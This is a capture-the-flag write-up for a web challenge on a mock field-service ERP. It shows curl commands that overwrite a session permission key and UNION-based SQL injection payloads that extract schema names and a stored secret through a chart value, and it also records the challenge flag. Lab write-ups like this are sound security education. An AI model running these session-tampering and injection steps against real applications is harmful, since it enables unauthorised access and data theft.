---
title: "Session Hijack of All Trades"
ctf: "0xV01D CTF 2026 Qualifiers"
date: 2026-12-31
category: web
flag_format: "0xV01D{...}"
author: "0xpoisonous"
team: "mast3rm1nds"
flag: "0xV01D{2816fdf4d06e6edc0d4d5e481d6b7a2717883ee4ee5ef2c6}"
---

# Session Hijack of All Trades

**0xV01D CTF 2026 Qualifiers · Web**  
Team **mast3rm1nds** · write-up by **0xpoisonous**

**Flag:** `0xV01D{2816fdf4d06e6edc0d4d5e481d6b7a2717883ee4ee5ef2c6}`

> FieldForge is a field service ERP for work orders and technicians. You've been handed a lowly technician account but management keeps the good reports to themselves. Dig around, promote yourself, and get at what you're not supposed to see.
>
> Login: `MaybeAdmin` / `password`

## Summary

FieldForge has a generic PHP session writer at `/ajax.php?op=session_set`. The Work Orders filter shows that `session` is a comma-separated path into `$_SESSION`, and `value` is stored without checking which key is written. Setting `permissions,51` to `rw` unlocks the Reports module. The report's `superselect,intervention_types` filter is a JSON list placed directly into the report SQL query, which gives a two-column UNION injection rendered by the chart. Extracting ASCII through the first numeric column from `information_schema` and `app_config` returns the flag.

```text
0xV01D{2816fdf4d06e6edc0d4d5e481d6b7a2717883ee4ee5ef2c6}
```

## 1. Sign in and read the menu

Log in at `/login.php` with the supplied technician account. The sidebar loads its modules from `/ajax.php?op=menu`:

```json
[
  {"id":23,"name":"Work Orders","directory":"workorders","permission":"rw"},
  {"id":31,"name":"Contacts","directory":"contacts","permission":"rw"},
  {"id":51,"name":"Reports","directory":"reports","permission":"-"}
]
```

`/controller.php?id_module=51` returns `You do not have access to this module.` at this point. Modules 23 and 31 are writable; Reports (module 51) is read-denied.

## 2. The Work Orders page leaks a session writer

The Work Orders page ends with this filter handler:

```js
fetch('/ajax.php?op=session_set&session=prefs,wo_types&value='
      + encodeURIComponent(JSON.stringify(ids)),
      { credentials: 'same-origin' })
```

`session_set` takes a comma-separated path. `prefs,wo_types` points at `$_SESSION["prefs"]["wo_types"]`, but the handler never checks that the path is restricted to the `prefs` subtree. The permission shown for each module in the menu comes from a `permission` value indexed by module id, so the equivalent path is `permissions,51`:

```bash
curl -s -b jar \
  "$HOST/ajax.php?op=session_set&session=permissions%2C51&value=rw"
# {"ok":true}

curl -s -b jar "$HOST/ajax.php?op=menu"
# ... {"id":51,"name":"Reports","directory":"reports","permission":"rw"} ...
```

After that request, Reports appears in the menu with permission `rw` and `/controller.php?id_module=51` renders the report. This is the "promote yourself" step: we changed our own session copy of the permission, not a database row.

## 3. The report filter is a SQL injection point

The Reports page writes its intervention-type checkboxes through the same session writer:

```js
fetch('/ajax.php?op=session_set&session=superselect,intervention_types&value='
      + encodeURIComponent(JSON.stringify(ids)),
      { credentials: 'same-origin' })
```

That session array is fed to the report query as the type list. The effect is visible before any injection: an empty list gives the original totals `2024:11, 2025:10, 2026:7`, while `[1]` gives `2024:3, 2025:3, 2026:2`. In other words, the JSON we send is consumed by SQL.

`[1]` works normally; `["1)"]` produces no data, and a payload that closes the list and comments out the rest returns the total:

```text
["1) OR 1=1 -- "]             -> 2024:28
["1) UNION SELECT 1999,4242 -- "] -> an extra 1999:4242 chart row
```

The report query returns two columns and the page renders both numbers in its chart, so the second step is to put a scalar subquery with `ascii(substr(...))` in the first column. `-- ` comments out the closing part of the original query.

## 4. Enumerate and dump through the chart

For each character, set `superselect,intervention_types` to a JSON list containing the injection and read the `chart-yr` value of the last union row:

```text
["1) UNION SELECT (SELECT ascii(substr((SELECT group_concat(table_name) FROM information_schema.tables WHERE table_schema=database()),1,1))),0 -- "]
```

Using that query for each position gives the table names:

```text
app_config,app_groups,app_modules,app_permissions,app_users,intervention_types,work_interventions
```

`information_schema.columns` gives 21 columns. The columns of `app_config` are exactly `k, v`; other relevant names are `app_users(id, id_group, password, username)`, `app_permissions(id_group, id_module, level)` and `app_modules(id, name, directory)`.

The final query is:

```sql
SELECT group_concat(concat(k,0x3a,v)) FROM app_config
```

Dumped character-by-character through the same numeric channel, it returns:

```text
flag:0xV01D{2816fdf4d06e6edc0d4d5e481d6b7a2717883ee4ee5ef2c6}
```

The accepted flag is the bare value, without the `_7a0b7809` instance suffix shown by the terminal panel. Submitting the bare value was accepted and gave 466 points.

## 5. Solver

[solve.py](solve.py) follows the full flow against a fresh instance: login, read the menu, set `permissions,51=rw`, confirm the menu permission, inject through `superselect,intervention_types`, dump `app_config` with ASCII character extraction, and print the flag.

```bash
python solve.py https://<instance-host>
```

It also accepts `MaybeAdmin` and `password` as optional second and third arguments. The script uses only the Python standard library.
